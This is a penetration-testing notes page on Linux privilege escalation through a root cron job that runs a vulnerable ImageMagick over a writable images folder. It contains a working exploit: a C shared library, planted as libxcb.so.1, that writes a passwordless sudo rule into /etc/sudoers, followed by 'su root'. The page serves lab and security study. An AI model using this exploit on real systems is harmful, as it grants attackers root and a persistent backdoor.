---
title: "ImageMagick Cron Job Abuse | Linux Privilege Escalation"
description: >-
  Cron Jobs - ImageMagick Exploitation notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: clock
layout:
  title:
    visible: true
---

# ImageMagick Cron Job

## What It Is

Cron jobs create privilege escalation paths when recurring root tasks execute writable scripts, unsafe relative paths, or vulnerable processors. The key is to prove that a low-privileged user controls something that a privileged scheduled task will run. This specific page focuses on **Cron Jobs - ImageMagick Exploitation** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
cat /etc/crontab
ls -la /etc/cron.*
systemctl list-timers --all
```

## Examples
In `/opt/`, you can find a `script.sh` script executed automatically

<figure><img src="../../.gitbook/assets/image (591).png" alt=""><figcaption></figcaption></figure>

```bash
cd /opt/app/static/assets/images
truncate -s 0 metadata.log
find /opt/app/static/assets/images/ -type f -name "*.jpg" | xargs /usr/bin/magick identify >> metadata.log
```

> This shell script starts by moving to the `/opt/app/static/assets/images` folder and then emptys the `metadata.log` file if it exists. Then, it searches for all `.jpg` files in this directory and uses ImageMagick's `identify` command to extract their metadata (size, format, color depth, etc.). This information is then stored in `metadata.log`. Thus, this script generates an updated metadata file for all JPG images in the specified folder.

The script uses **ImageMagick**, a vulnerable version.

```bash
magicks --version
```

<figure><img src="../../.gitbook/assets/image (592).png" alt=""><figcaption></figcaption></figure>

### Exploitation via `LD_PRELOAD`

We create a `a.c` file:

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("echo 'developer ALL=(ALL) NOPASSWD:ALL' | sudo tee -a /etc/sudoers");
}
```

Compilation :

```bash
gcc -fPIC -shared -o ./libxcb.so.1 a.c -nostartfiles
```

<figure><img src="../../.gitbook/assets/image (597).png" alt=""><figcaption></figcaption></figure>

It is added to the directory monitored and executable by `ImageMagick`. Then we execute:

```bash
su root
```

<figure><img src="../../.gitbook/assets/image (598).png" alt=""><figcaption></figcaption></figure>
